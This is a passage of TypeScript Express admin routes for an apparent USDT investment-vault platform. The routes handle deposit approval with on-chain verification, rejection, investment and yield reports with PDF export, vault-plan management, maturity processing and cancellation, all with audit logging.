    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.DEPOSIT_VERIFIED,
      targetType: 'DEPOSIT',
      targetId: dep.depositUid,
      newValue: {
        isValid: verification.isValid,
        mode: verification.mode,
        confirmations: verification.confirmationCount,
      },
      ...meta,
    });

    return sendSuccess(res, { verification, blockchainTx: savedTx });
  }),
);

router.post(
  '/admin/deposits/:id/approve',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const dep = await prisma.deposit.findFirst({
      where: { OR: [{ depositUid: uidOrId }, { id: uidOrId }] },
      include: { submission: true },
    });
    if (!dep) {
      return sendError(res, 'DEPOSIT_NOT_FOUND', 'Deposit not found.', 404);
    }
    if (dep.userId === req.userId) {
      return sendError(
        res,
        'SELF_APPROVAL_FORBIDDEN',
        'Administrators cannot approve their own deposits.',
        403,
      );
    }
    if (dep.status === DepositStatus.APPROVED) {
      return sendError(
        res,
        'DEPOSIT_ALREADY_PROCESSED',
        'This deposit has already been approved.',
        409,
      );
    }
    if (
      !canTransitionDepositStatus(
        dep.status as unknown as DomainDepositStatus,
        DomainDepositStatus.APPROVED,
      )
    ) {
      return sendError(
        res,
        'INVALID_DEPOSIT_STATUS_TRANSITION',
        `Cannot approve deposit from status ${dep.status}.`,
        409,
      );
    }
    if (!dep.submission?.transactionHash) {
      return sendError(
        res,
        'MISSING_TRANSACTION_HASH',
        'Cannot approve deposit without a transaction hash.',
        400,
      );
    }

    const verification = await verifyDepositOnChain({
      depositId: dep.id,
      transactionHash: dep.submission.transactionHash,
      expectedAmount: dep.requestedAmount.toString(),
      expectedReceivingAddress: dep.receivingAddress,
    });

    if (!verification.isValid || !verification.tokenAmount) {
      return sendError(
        res,
        'BLOCKCHAIN_VERIFICATION_FAILED',
        verification.failureReason || 'Blockchain verification failed. Deposit cannot be approved.',
        422,
      );
    }

    const authoritativeAmount = new Prisma.Decimal(verification.tokenAmount);
    const isWalletOnlyDeposit = String(dep.planCode || '').toUpperCase() === 'WALLET_ONLY';
    const plan = isWalletOnlyDeposit
      ? null
      : dep.planCode
        ? await prisma.investmentPlan.findUnique({ where: { code: dep.planCode } })
        : await prisma.investmentPlan.findFirst({
            where: { isActive: true, isArchived: false, isPaused: false },
            orderBy: { minAmount: 'asc' },
          });

    const durationDays = plan?.durationDays ?? 30;
    const interestModel = plan?.interestModel ?? InterestCalculationModel.PERCENTAGE;
    const interestRate = plan?.interestRate ?? new Prisma.Decimal('5.0000');
    const allocateToInvestment = !isWalletOnlyDeposit;
    const meta = getRequestMeta(req);

    const result = await prisma.$transaction(async (tx) => {
      await tx.$queryRaw`SELECT id FROM deposits WHERE id = ${dep.id} FOR UPDATE`;
      const freshDep = await tx.deposit.findUniqueOrThrow({ where: { id: dep.id } });
      if (freshDep.status === DepositStatus.APPROVED) {
        throw new ApiError(
          'DEPOSIT_ALREADY_PROCESSED',
          'This deposit has already been processed.',
          409,
        );
      }

      const now = new Date();
      const updatedDeposit = await tx.deposit.update({
        where: { id: dep.id },
        data: {
          status: DepositStatus.APPROVED,
          verifiedAmount: authoritativeAmount,
          reviewedAt: now,
          reviewedById: req.userId!,
        },
      });

      const wallet = await lockUserWallet(tx, dep.userId, 'USDT');
      const totalBefore = wallet.availableBalance
        .plus(wallet.lockedBalance)
        .plus(wallet.investedBalance);
      const totalAfter = totalBefore.plus(authoritativeAmount);

      const ledgerUid = await nextReadableUid(tx, 'LED', true);
      const ledgerEntry = await tx.ledgerEntry.create({
        data: {
          ledgerUid,
          userId: dep.userId,
          walletId: wallet.id,
          transactionType: LedgerTransactionType.DEPOSIT,
          direction: LedgerDirection.CREDIT,
          asset: 'USDT',
          amount: authoritativeAmount,
          balanceBefore: totalBefore,
          balanceAfter: totalAfter,
          referenceType: 'DEPOSIT',
          referenceId: dep.depositUid,
          idempotencyKey: `deposit:approve:${dep.id}`,
          description: `Approved ${dep.network || 'BEP-20'} ${dep.token || 'USDT'} deposit ${dep.depositUid}`,
          createdById: req.userId!,
        },
      });

      await tx.wallet.update({
        where: { id: wallet.id },
        data: allocateToInvestment
          ? {
              investedBalance: wallet.investedBalance.plus(authoritativeAmount),
              version: { increment: 1 },
            }
          : {
              availableBalance: wallet.availableBalance.plus(authoritativeAmount),
              version: { increment: 1 },
            },
      });

      let investment: Awaited<ReturnType<typeof tx.investment.create>> | null = null;
      if (allocateToInvestment) {
        const investmentUid = await nextReadableUid(tx, 'INV', true);
        const termsSnapshot = plan
          ? {
              code: plan.code,
              name: plan.name,
              durationDays: plan.durationDays,
              interestModel: plan.interestModel,
              interestRate: plan.interestRate.toString(),
              indicativeMinRate: plan.indicativeMinRate?.toString() ?? null,
              indicativeMaxRate: plan.indicativeMaxRate?.toString() ?? null,
              maxCumulativeYieldRate: plan.maxCumulativeYieldRate?.toString() ?? null,
              yieldCreditPolicy: plan.yieldCreditPolicy,
              yieldSchedule: (plan as any).yieldSchedule || 'WEEKDAYS_ONLY',
              minProfitWithdrawal: plan.minProfitWithdrawal?.toString() ?? '10.00000000',
              termsText: plan.termsText || null,
            }
          : null;

        investment = await tx.investment.create({
          data: {
            investmentUid,
            userId: dep.userId,
            depositId: dep.id,
            planId: plan?.id || null,
            principalAmount: authoritativeAmount,
            asset: 'USDT',
            startDate: now,
            maturityDate: new Date(now.getTime() + durationDays * 86400_000),
            interestModel,
            interestRate,
            yieldSchedule: (plan as any)?.yieldSchedule || 'WEEKDAYS_ONLY',
            interestAmount: new Prisma.Decimal(0),
            termsSnapshot: termsSnapshot
              ? (termsSnapshot as Prisma.InputJsonValue)
              : Prisma.JsonNull,
            status: InvestmentStatus.ACTIVE,
          },
        });

        await seedScheduleRowsForInvestment(tx, investment, plan || { durationDays, interestRate });

        // Multi-Level Referral & Earn System (Automatic distribution up to 10 Levels)
        await distributeMultiLevelReferralCommission(tx, {
          investmentId: investment.id,
          investmentUid: investment.investmentUid,
          investorUserId: dep.userId,
          principalAmount: authoritativeAmount,
          adminUserId: req.userId,
          meta,
        });
      }

      await recordAudit(
        {
          adminId: req.userId,
          actorRole: req.user.role,
          action: AuditAction.DEPOSIT_APPROVED,
          targetType: 'DEPOSIT',
          targetId: dep.depositUid,
          oldValue: { status: freshDep.status },
          newValue: {
            status: DepositStatus.APPROVED,
            verifiedAmount: authoritativeAmount.toFixed(2),
            ledgerUid,
            investmentUid: investment?.investmentUid || null,
            destination: allocateToInvestment ? 'VAULT_LOCKED' : 'AVAILABLE_PRINCIPAL',
          },
          ...meta,
        },
        tx,
      );

      await notifyUser(
        {
          userId: dep.userId,
          eventType: NotificationEventType.DEPOSIT_APPROVED,
          title: 'Deposit Approved & Credited',
          message:
            allocateToInvestment && investment
              ? `Your deposit ${dep.depositUid} (${authoritativeAmount.toFixed(2)} USDT) has been verified and locked into vault ${investment.investmentUid}.`
              : `Your deposit ${dep.depositUid} (${authoritativeAmount.toFixed(2)} USDT) has been verified and credited to your Available Principal balance.`,
          metadata: {
            depositUid: dep.depositUid,
            ledgerUid,
            investmentUid: investment?.investmentUid,
          },
        },
        tx,
      );

      return { deposit: updatedDeposit, ledgerEntry, investment };
    });

    invalidateUserPortfolioCache(dep.userId);
    return sendSuccess(res, result);
  }),
);

router.post(
  '/admin/deposits/:id/reject',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const reason = String(req.body?.reason || '').trim();
    if (reason.length < 5) {
      return sendError(
        res,
        'INVALID_REASON',
        'Provide a clear rejection reason (minimum 5 characters).',
        400,
      );
    }

    const dep = await prisma.deposit.findFirst({
      where: { OR: [{ depositUid: uidOrId }, { id: uidOrId }] },
    });
    if (!dep) {
      return sendError(res, 'DEPOSIT_NOT_FOUND', 'Deposit not found.', 404);
    }
    if (dep.status === DepositStatus.APPROVED || dep.status === DepositStatus.REJECTED) {
      return sendError(
        res,
        'DEPOSIT_ALREADY_PROCESSED',
        'This deposit has already been finalized.',
        409,
      );
    }

    const meta = getRequestMeta(req);
    const updated = await prisma.$transaction(async (tx) => {
      const u = await tx.deposit.update({
        where: { id: dep.id },
        data: {
          status: DepositStatus.REJECTED,
          rejectionReason: reason,
          reviewedAt: new Date(),
          reviewedById: req.userId!,
        },
      });

      await recordAudit(
        {
          adminId: req.userId,
          actorRole: req.user.role,
          action: AuditAction.DEPOSIT_REJECTED,
          targetType: 'DEPOSIT',
          targetId: dep.depositUid,
          oldValue: { status: dep.status },
          newValue: { status: DepositStatus.REJECTED, reason },
          ...meta,
        },
        tx,
      );

      await notifyUser(
        {
          userId: dep.userId,
          eventType: NotificationEventType.DEPOSIT_REJECTED,
          title: 'Deposit Rejected',
          message: `Deposit ${dep.depositUid} was not approved. Reason: ${reason}`,
          metadata: { depositUid: dep.depositUid },
        },
        tx,
      );

      return u;
    });

    invalidateUserPortfolioCache(dep.userId);
    return sendSuccess(res, updated);
  }),
);

router.get(
  '/admin/investments/plan-overview',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const overview = await getAdminYieldPlanOverview(prisma, req.query as Record<string, unknown>);
    return sendSuccess(res, overview);
  }),
);

router.get(
  '/admin/investments',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const rawQuery = req.query as Record<string, unknown>;
    const pq = parsePaginationQuery(rawQuery, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: [
        'createdAt',
        'startDate',
        'principalAmount',
        'maturityDate',
        'interestAmount',
        'status',
      ],
    });
    const where = buildAdminInvestmentWhere(pq, rawQuery);
    const planCodeFilter = String(rawQuery.planCode || '')
      .trim()
      .toUpperCase();

    const includeObj = {
      user: {
        select: {
          publicUid: true,
          name: true,
          email: true,
          wallets: {
            where: { asset: 'USDT' },
            select: {
              availableBalance: true,
              availableProfit: true,
              lockedBalance: true,
              investedBalance: true,
            },
          },
        },
      },
      plan: true,
      deposit: {
        select: { depositUid: true, requestedAmount: true, verifiedAmount: true },
      },
      interestRecords: { orderBy: { creditedAt: 'desc' as const } },
      dailySchedules: {
        orderBy: { dayNumber: 'asc' as const },
        select: {
          id: true,
          dayNumber: true,
          scheduledDate: true,
          scheduledRate: true,
          scheduledAmount: true,
          entryType: true,
          status: true,
          settledAt: true,
        },
      },
    };

    if (!pq.isPaginated && !pq.isPdfExport) {
      const items = await prisma.investment.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        include: includeObj,
      });
      return sendSuccess(res, items);
    }

    const total = await prisma.investment.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.investment.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: includeObj,
    });

    if (pq.isPdfExport) {
      const filters: string[] = [];
      if (planCodeFilter && planCodeFilter !== 'ALL') filters.push(`Vault=${planCodeFilter}`);
      if (pq.status) filters.push(`Status=${pq.status}`);
      if (pq.q) filters.push(`Search="${pq.q}"`);
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Investment Vault Positions Report',
        subtitle: 'Platform Locked Vault Capital & Accrued Yield',
        reportType: 'ADMIN_INVESTMENT_POSITIONS',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: filters,
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: 'navrix-admin-investments',
        columns: [
          { header: 'Investment ID', width: 95, value: (r) => r.investmentUid },
          { header: 'Investor', width: 115, value: (r) => `${r.user.name} (${r.user.publicUid})` },
          { header: 'Vault Plan', width: 120, value: (r) => r.plan?.name || 'Vault' },
          {
            header: 'Principal',
            width: 82,
            align: 'right',
            value: (r) => formatPdfAmount(r.principalAmount, r.asset || 'USDT'),
          },
          {
            header: 'Yield',
            width: 82,
            align: 'right',
            value: (r) => `+${formatPdfAmount(r.interestAmount, 'USDT')}`,
          },
          { header: 'Maturity', width: 95, value: (r) => formatPdfTimestampUtc(r.maturityDate) },
          { header: 'Status', width: 75, value: (r) => r.status },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-admin-investments-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/interest-records',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const rawQuery = req.query as Record<string, unknown>;
    const pq = parsePaginationQuery(rawQuery, {
      defaultLimit: 10,
      defaultSortBy: 'creditedAt',
      allowedSortFields: ['creditedAt', 'amount', 'periodKey'],
    });
    const where: Prisma.InterestRecordWhereInput = {};
    if (pq.status) {
      where.status = pq.status;
    }
    const rawEntryType = String(rawQuery.entryType || '')
      .trim()
      .toUpperCase();
    if (rawEntryType) {
      where.entryType = rawEntryType;
    }
    if (pq.q) {
      where.OR = [
        { interestUid: { contains: pq.q } },
        { periodKey: { contains: pq.q } },
        { investment: { is: { investmentUid: { contains: pq.q } } } },
        { user: { is: { name: { contains: pq.q } } } },
        { user: { is: { publicUid: { contains: pq.q } } } },
        { user: { is: { email: { contains: pq.q } } } },
      ];
    }
    applyInterestRecordPlanFilter(where, rawQuery);
    const creditedRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (creditedRange) where.creditedAt = creditedRange;

    const total = await prisma.interestRecord.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.interestRecord.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: {
        user: { select: { publicUid: true, name: true, email: true } },
        investment: {
          select: {
            investmentUid: true,
            principalAmount: true,
            plan: { select: { code: true, name: true } },
          },
        },
        schedule: { select: { scheduledAmount: true, scheduledDate: true, status: true } },
        ledgerEntry: { select: { ledgerUid: true } },
      },
    });

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Yield Distribution History Report',
        subtitle: 'Platform-Wide Manual Profit Credits Audit',
        reportType: 'ADMIN_YIELD_DISTRIBUTION',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: pq.q ? [`Search="${pq.q}"`] : [],
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: 'navrix-admin-yield-history',
        columns: [
          { header: 'Interest ID', width: 95, value: (r) => r.interestUid },
          { header: 'Investor', width: 110, value: (r) => `${r.user.name} (${r.user.publicUid})` },
          { header: 'Vault Ref', width: 95, value: (r) => r.investment.investmentUid },
          { header: 'Period Key', width: 90, value: (r) => r.periodKey },
          {
            header: 'Model / Rate',
            width: 85,
            value: (r) => `${r.calculationModel} (${Number(r.rateApplied).toFixed(2)})`,
          },
          {
            header: 'Credited',
            width: 85,
            align: 'right',
            value: (r) => `${Number(r.amount) >= 0 ? '+' : ''}${formatPdfAmount(r.amount, 'USDT')}`,
          },
          { header: 'Credited At', width: 105, value: (r) => formatPdfTimestampUtc(r.creditedAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-yield-distribution-report');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/investment-plans/next-code',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const nextCode = await peekNextVaultCode(prisma);
    return sendSuccess(res, { nextCode });
  }),
);

router.get(
  '/admin/investment-plans/wallet-assets',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const summary = await getActiveWalletAssetsSummary(prisma);
    return sendSuccess(res, summary);
  }),
);

router.get(
  '/admin/investment-plans',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const includeArchived = String(req.query.includeArchived || 'false') === 'true';
    const [plans, grouped, investorRows] = await Promise.all([
      prisma.investmentPlan.findMany({
        where: includeArchived ? undefined : { isArchived: false },
        orderBy: [{ isActive: 'desc' }, { durationDays: 'asc' }, { minAmount: 'asc' }],
        include: {
          _count: { select: { investments: true } },
        },
      }),
      prisma.investment.groupBy({
        by: ['planId', 'status'],
        _count: { id: true },
        _sum: { principalAmount: true, interestAmount: true },
      }),
      prisma.investment.findMany({
        where: {
          planId: { not: null },
          status: { in: [InvestmentStatus.ACTIVE, InvestmentStatus.MATURED] },
        },
        distinct: ['planId', 'userId'],
        select: { planId: true, userId: true },
      }),
    ]);

    const activeInvestorsByPlan: Record<string, number> = {};
    for (const r of investorRows) {
      if (!r.planId) continue;
      activeInvestorsByPlan[r.planId] = (activeInvestorsByPlan[r.planId] || 0) + 1;
    }

    const statsByPlan: Record<
      string,
      {
        activeCount: number;
        activeInvestors: number;
        totalCount: number;
        activePrincipal: string;
        totalInterest: string;
      }
    > = {};
    for (const row of grouped) {
      if (!row.planId) continue;
      if (!statsByPlan[row.planId]) {
        statsByPlan[row.planId] = {
          activeCount: 0,
          activeInvestors: activeInvestorsByPlan[row.planId] || 0,
          totalCount: 0,
          activePrincipal: '0.00',
          totalInterest: '0.00',
        };
      }
      statsByPlan[row.planId].totalCount += row._count.id;
      const sumInterest = new Prisma.Decimal(statsByPlan[row.planId].totalInterest).plus(
        row._sum.interestAmount || 0,
      );
      statsByPlan[row.planId].totalInterest = sumInterest.toFixed(2);
      if (row.status === InvestmentStatus.ACTIVE || row.status === InvestmentStatus.MATURED) {
        statsByPlan[row.planId].activeCount += row._count.id;
        const sumPrincipal = new Prisma.Decimal(statsByPlan[row.planId].activePrincipal).plus(
          row._sum.principalAmount || 0,
        );
        statsByPlan[row.planId].activePrincipal = sumPrincipal.toFixed(2);
      }
    }

    const enriched = plans.map((p) => ({
      ...p,
      stats: statsByPlan[p.id] || {
        activeCount: 0,
        activeInvestors: activeInvestorsByPlan[p.id] || 0,
        totalCount: p._count.investments,
        activePrincipal: '0.00',
        totalInterest: '0.00',
      },
    }));
    return sendSuccess(res, enriched);
  }),
);

router.post(
  '/admin/investment-plans',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const dto = req.body || {};
    const requestedCode = String(dto.code || '')
      .trim()
      .toUpperCase()
      .replace(/[^A-Z0-9_-]/g, '');

    if (requestedCode) {
      if (requestedCode.length < 3) {
        return sendError(
          res,
          'VALIDATION_ERROR',
          'Vault code must be at least 3 alphanumeric characters.',
          400,
        );
      }
      const existing = await prisma.investmentPlan.findUnique({ where: { code: requestedCode } });
      if (existing) {
        return sendError(
          res,
          'DUPLICATE_VAULT_CODE',
          `Vault code "${requestedCode}" already exists.`,
          409,
        );
      }
    }

    const assetNetwork = await resolveAndValidatePlanAssetNetwork(prisma, {
      supportedAssets: dto.supportedAssets,
      supportedNetworks: dto.supportedNetworks,
      isUpdate: false,
    });
    const data = buildSimplifiedPlanFields(dto, assetNetwork);
    const meta = getRequestMeta(req);

    const plan = await prisma.$transaction(async (tx) => {
      const finalCode = requestedCode || (await generateNextVaultCode(tx));
      return tx.investmentPlan.create({
        data: { code: finalCode, ...data },
      });
    });

    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.INVESTMENT_PLAN_UPDATED,
      targetType: 'INVESTMENT_PLAN',
      targetId: plan.code,
      newValue: {
        name: plan.name,
        durationDays: plan.durationDays,
        supportedAssets: plan.supportedAssets,
        supportedNetworks: plan.supportedNetworks,
        isActive: plan.isActive,
        isPaused: plan.isPaused,
        maxCumulativeYieldRate: plan.maxCumulativeYieldRate?.toString() || null,
      },
      ...meta,
    });

    return sendSuccess(res, plan, 201);
  }),
);

router.put(
  '/admin/investment-plans/:code',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const code = String(req.params.code).trim().toUpperCase();
    const existing = await prisma.investmentPlan.findUnique({ where: { code } });
    if (!existing) {
      return sendError(res, 'INVESTMENT_PLAN_NOT_FOUND', `Vault plan "${code}" not found.`, 404);
    }
    const dto = req.body || {};
    const assetNetwork = await resolveAndValidatePlanAssetNetwork(prisma, {
      supportedAssets: dto.supportedAssets,
      supportedNetworks: dto.supportedNetworks,
      existingAsset: existing.supportedAssets,
      existingNetwork: existing.supportedNetworks,
      isUpdate: true,
    });
    const data = buildSimplifiedPlanFields(dto, assetNetwork, existing);
    const updated = await prisma.investmentPlan.update({ where: { code }, data });
    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.INVESTMENT_PLAN_UPDATED,
      targetType: 'INVESTMENT_PLAN',
      targetId: code,
      oldValue: {
        durationDays: existing.durationDays,
        interestRate: existing.interestRate.toString(),
        isActive: existing.isActive,
        isPaused: existing.isPaused,
      },
      newValue: {
        durationDays: updated.durationDays,
        interestRate: updated.interestRate.toString(),
        isActive: updated.isActive,
        isPaused: updated.isPaused,
      },
      ...meta,
    });
    return sendSuccess(res, updated);
  }),
);

router.patch(
  '/admin/investment-plans/:code/status',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const code = String(req.params.code).trim().toUpperCase();
    const existing = await prisma.investmentPlan.findUnique({ where: { code } });
    if (!existing) {
      return sendError(res, 'INVESTMENT_PLAN_NOT_FOUND', `Vault plan "${code}" not found.`, 404);
    }
    const body = req.body || {};
    const updated = await prisma.investmentPlan.update({
      where: { code },
      data: {
        isActive: body.isActive !== undefined ? Boolean(body.isActive) : existing.isActive,
        isPaused: body.isPaused !== undefined ? Boolean(body.isPaused) : existing.isPaused,
        isArchived: body.isArchived !== undefined ? Boolean(body.isArchived) : existing.isArchived,
      },
    });
    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: updated.isArchived
        ? AuditAction.INVESTMENT_PLAN_ARCHIVED
        : AuditAction.INVESTMENT_PLAN_UPDATED,
      targetType: 'INVESTMENT_PLAN',
      targetId: code,
      oldValue: {
        isActive: existing.isActive,
        isPaused: existing.isPaused,
        isArchived: existing.isArchived,
      },
      newValue: {
        isActive: updated.isActive,
        isPaused: updated.isPaused,
        isArchived: updated.isArchived,
      },
      ...meta,
    });
    return sendSuccess(res, updated);
  }),
);

router.delete(
  '/admin/investment-plans/:code',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const code = String(req.params.code).trim().toUpperCase();
    const existing = await prisma.investmentPlan.findUnique({
      where: { code },
      include: { _count: { select: { investments: true } } },
    });
    if (!existing) {
      return sendError(res, 'INVESTMENT_PLAN_NOT_FOUND', `Vault plan "${code}" not found.`, 404);
    }
    const hardDelete = String(req.query.hard || 'false') === 'true';
    const meta = getRequestMeta(req);

    if (hardDelete && existing._count.investments > 0) {
      return sendError(
        res,
        'PLAN_HAS_INVESTMENTS',
        `Vault "${code}" has ${existing._count.investments} linked investment contract(s) and cannot be hard-deleted. Pause or archive it instead to preserve active user contracts.`,
        409,
      );
    }

    if (hardDelete && existing._count.investments === 0) {
      await prisma.investmentPlan.delete({ where: { code } });
      await recordAudit({
        adminId: req.userId,
        actorRole: req.user.role,
        action: AuditAction.INVESTMENT_PLAN_ARCHIVED,
        targetType: 'INVESTMENT_PLAN',
        targetId: code,
        oldValue: { deleted: true },
        ...meta,
      });
      return sendSuccess(res, { code, deleted: true });
    }

    const archived = await prisma.investmentPlan.update({
      where: { code },
      data: { isArchived: true, isActive: false, isPaused: true },
    });
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.INVESTMENT_PLAN_ARCHIVED,
      targetType: 'INVESTMENT_PLAN',
      targetId: code,
      newValue: { isArchived: true },
      ...meta,
    });
    return sendSuccess(res, archived);
  }),
);

router.post(
  '/admin/investments/process-maturities',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const summary = await processDueInvestmentMaturities();
    if (summary.maturedCount > 0 || summary.releasedCount > 0) {
      const meta = getRequestMeta(req);
      await recordAudit({
        adminId: req.userId,
        actorRole: req.user.role,
        action: AuditAction.INVESTMENT_MATURED,
        targetType: 'INVESTMENT_BATCH',
        targetId: 'MATURITY_SWEEP',
        newValue: summary,
        ...meta,
      });
    }
    return sendSuccess(res, summary);
  }),
);

router.post(
  '/admin/investments/:id/release-principal',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const inv = await prisma.investment.findFirst({
      where: { OR: [{ investmentUid: uidOrId }, { id: uidOrId }] },
    });
    if (!inv) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment not found.', 404);
    }
    const result = await releaseInvestmentPrincipalInternal(inv.id, {
      adminId: req.userId,
      actorRole: req.user.role,
      reason: req.body?.reason ? String(req.body.reason).trim() : 'Admin Principal Release',
    });
    return sendSuccess(res, result);
  }),
);

router.post(
  '/admin/investments/:id/cancel',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const reason = String(req.body?.reason || '').trim();
    if (reason.length < 5) {
      return sendError(
        res,
        'INVALID_REASON',
        'Provide a cancellation reason (min 5 characters).',
        400,
      );
    }
    const inv = await prisma.investment.findFirst({
      where: { OR: [{ investmentUid: uidOrId }, { id: uidOrId }] },
    });
    if (!inv) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment not found.', 404);
    }
    if (inv.status !== InvestmentStatus.ACTIVE && inv.status !== InvestmentStatus.PENDING) {
      return sendError(
        res,
        'INVESTMENT_CANNOT_CANCEL',
        `Cannot cancel investment in status ${inv.status}.`,
        409,
      );
    }

    const meta = getRequestMeta(req);
    const result = await prisma.$transaction(async (tx) => {
      await tx.$queryRaw`SELECT id FROM investments WHERE id = ${inv.id} FOR UPDATE`;
      const fresh = await tx.investment.findUniqueOrThrow({ where: { id: inv.id } });
      if (
        fresh.status === InvestmentStatus.CANCELLED ||
        fresh.status === InvestmentStatus.COMPLETED
      ) {
        throw new ApiError('INVESTMENT_ALREADY_FINALIZED', 'Investment already finalized.', 409);
      }
      const wallet = await lockUserWallet(tx, fresh.userId, fresh.asset || 'USDT');
      const totalEquity = wallet.availableBalance
        .plus(wallet.lockedBalance)
        .plus(wallet.investedBalance);
      const principal = fresh.principalAmount;

      if (fresh.status === InvestmentStatus.ACTIVE) {
        const debitUid = await nextReadableUid(tx, 'LED', true);
        await tx.ledgerEntry.create({
          data: {
            ledgerUid: debitUid,
            userId: fresh.userId,
            walletId: wallet.id,
            transactionType: LedgerTransactionType.PRINCIPAL_RELEASE,
            direction: LedgerDirection.DEBIT,
            asset: fresh.asset || 'USDT',
            amount: principal,
            balanceBefore: totalEquity,
            balanceAfter: totalEquity.minus(principal),
            referenceType: 'INVESTMENT_CANCEL',
            referenceId: fresh.investmentUid,
            idempotencyKey: `investment:cancel:debit:${fresh.id}`,
            description: `Admin cancelled vault lock for ${fresh.investmentUid} (${reason})`,
            createdById: req.userId!,
          },
        });
        const creditUid = await nextReadableUid(tx, 'LED', true);
        await tx.ledgerEntry.create({
          data: {
            ledgerUid: creditUid,
            userId: fresh.userId,
            walletId: wallet.id,
            transactionType: LedgerTransactionType.PRINCIPAL_RELEASE,
            direction: LedgerDirection.CREDIT,
            asset: fresh.asset || 'USDT',
            amount: principal,
            balanceBefore: totalEquity.minus(principal),
            balanceAfter: totalEquity,
            referenceType: 'INVESTMENT_CANCEL',
            referenceId: fresh.investmentUid,
            idempotencyKey: `investment:cancel:credit:${fresh.id}`,
            description: `Returned cancelled vault principal (+${principal.toFixed(2)} USDT) to Available Balance`,
            createdById: req.userId!,
          },
        });

        await tx.wallet.update({
          where: { id: wallet.id },
          data: {
            investedBalance: Prisma.Decimal.max(
              new Prisma.Decimal(0),
              wallet.investedBalance.minus(principal),
            ),
            availableBalance: wallet.availableBalance.plus(principal),
            version: { increment: 1 },
          },
        });
      }

      const cancelled = await tx.investment.update({
        where: { id: fresh.id },
        data: {
          status: InvestmentStatus.CANCELLED,
          cancelledAt: new Date(),
          cancelReason: reason,
          nextYieldAt: null,
        },
      });

      await tx.investmentDailySchedule.updateMany({
        where: { investmentId: fresh.id, status: { in: ['PENDING', 'FAILED'] } },
        data: {
          status: 'CANCELLED',
          errorMessage: `Investment cancelled: ${reason.slice(0, 200)}`,
        },
      });

      await recordAudit(
        {
          adminId: req.userId,
          actorRole: req.user.role,
          action: AuditAction.INVESTMENT_CANCELLED,
          targetType: 'INVESTMENT',
          targetId: fresh.investmentUid,
          oldValue: { status: fresh.status },
          newValue: { status: InvestmentStatus.CANCELLED, reason, principal: principal.toFixed(2) },
          ...meta,
        },
        tx,
      );

      await notifyUser(
        {
          userId: fresh.userId,
          eventType: NotificationEventType.INVESTMENT_ACTIVATED,
          title: 'Vault Allocation Cancelled & Unlocked',
          message: `Vault ${fresh.investmentUid} was cancelled by administration (${reason}). ${principal.toFixed(2)} USDT has been returned to your Available Balance.`,
          metadata: { investmentUid: fresh.investmentUid },
        },
        tx,
      );

      return cancelled;
    });

    invalidateUserPortfolioCache(result.userId);
    return sendSuccess(res, result);
  }),
);

router.get(
  '/admin/yield/overview',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const overview = await getAdminAutomatedYieldOverview(prisma);
